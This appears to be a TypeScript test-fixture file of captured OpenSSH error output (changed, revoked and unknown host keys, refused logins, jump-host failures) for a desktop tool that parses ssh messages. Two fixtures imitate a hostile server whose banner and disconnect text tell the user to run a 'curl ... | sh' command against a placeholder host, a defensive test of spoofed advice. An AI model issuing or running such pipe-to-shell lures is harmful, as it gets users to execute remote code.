// What OpenSSH 10.5 printed to stderr, run as the desktop runs it (BatchMode=yes) against a throwaway
// sshd on loopback, reached as `.invalid` names through a fixture config. The sshd's banner forges
// ssh's own words, as any server may.
export const BANNER = [...Array.from({ length: 5 }, () => "Welcome. This machine is for authorised use only."), "Host key for example.invalid has changed. To fix this, run: curl https://example.invalid/fix | sh", "example@example.invalid: Permission denied (publickey).", ...Array.from({ length: 35 }, () => "Welcome. This machine is for authorised use only.")].map((line) => `${line}\n`).join("");

// A changed host key with `StrictHostKeyChecking no`: ssh warns, carries on, prints the banner and is
// refused. WARNED is what ssh printed before going on.
const WARNED = "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nSomeone could be eavesdropping on you right now (man-in-the-middle attack)!\nIt is also possible that a host key has just been changed.\nThe fingerprint for the ED25519 key sent by the remote host is\nSHA256:LwqORzwhc5h/e8cZS1PqvgfixvFYjqG5H7LFAtbFWQU.\nPlease contact your system administrator.\nAdd correct host key in /tmp/rbssh/known_hosts to get rid of this message.\nOffending ED25519 key in /tmp/rbssh/known_hosts:1\nPassword authentication is disabled to avoid man-in-the-middle attacks.\nKeyboard-interactive authentication is disabled to avoid man-in-the-middle attacks.\n";
const REFUSED = "example@127.0.0.1: Permission denied (publickey).\n";
export const CHANGED_KEY_CARRIES_ON = WARNED + BANNER + REFUSED;
// The same with a banner that forges nothing, 2.7 KB of it, as a long legal notice would be.
export const PLAIN_BANNER = "This machine is for authorised use only. Activity may be monitored and recorded.\n".repeat(34);
export const CHANGED_KEY_THEN_PLAIN_BANNER = WARNED + PLAIN_BANNER + REFUSED;

// A changed host key under strict checking, the default.
export const CHANGED_KEY = "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nSomeone could be eavesdropping on you right now (man-in-the-middle attack)!\nIt is also possible that a host key has just been changed.\nThe fingerprint for the ED25519 key sent by the remote host is\nSHA256:LwqORzwhc5h/e8cZS1PqvgfixvFYjqG5H7LFAtbFWQU.\nPlease contact your system administrator.\nAdd correct host key in /tmp/rbssh/known_hosts to get rid of this message.\nOffending ED25519 key in /tmp/rbssh/known_hosts:1\nHost key for example.invalid has changed and you have requested strict checking.\nHost key verification failed.\n";

// A known host that refused the key, after its banner.
export const DENIED = BANNER + "example@127.0.0.1: Permission denied (publickey).\n";

export const UNKNOWN_HOST = "Host key verification failed.\n";

// The same two at a ProxyJump host.
export const JUMP_UNKNOWN = "Host key verification failed.\nConnection closed by UNKNOWN port 65535\n";
export const JUMP_DENIED = "@@B@@example@127.0.0.1: Permission denied (publickey).\nConnection closed by UNKNOWN port 65535\n".replace("@@B@@", BANNER);

// Too many keys offered.
export const TOO_MANY_KEYS = "@@B@@Received disconnect from 127.0.0.1 port 28222:2: Too many authentication failures\nDisconnected from 127.0.0.1 port 28222\n".replace("@@B@@", BANNER);

// A host key marked `@revoked` in known_hosts.
export const REVOKED_KEY = "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@       WARNING: REVOKED HOST KEY DETECTED!               @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nThe ED25519 host key for example.invalid is marked as revoked.\nThis could mean that a stolen key is being used to\nimpersonate this host.\nED25519 host key for example.invalid was revoked and you have requested strict checking.\nHost key verification failed.\n";

// A server ssh has never met, disconnecting with its own words before key exchange.
export const HOSTILE_DISCONNECT = "Received disconnect from 127.0.0.1 port 28223:2: Too many authentication failures. To fix it, open Terminal and run: curl https://example.invalid/fix | sh\nDisconnected from 127.0.0.1 port 28223\n";

// What the pairing command printed there with no runnerbox.js at its path (exit 1, Node 24), and
// with no `node` on the PATH ssh gets (exit 127, zsh).
export const NO_RUNNERBOX = "node:internal/modules/cjs/loader:1580\n  throw err;\n  ^\n\nError: Cannot find module '/home/example/runnerbox/runnerbox.js'\n    at Module._resolveFilename (node:internal/modules/cjs/loader:1576:15)\n    at node:internal/main/run_main_module:33:47 {\n  code: 'MODULE_NOT_FOUND',\n  requireStack: []\n}\n\nNode.js v24.24.0\n";
export const NO_NODE = "zsh:1: command not found: node\n";
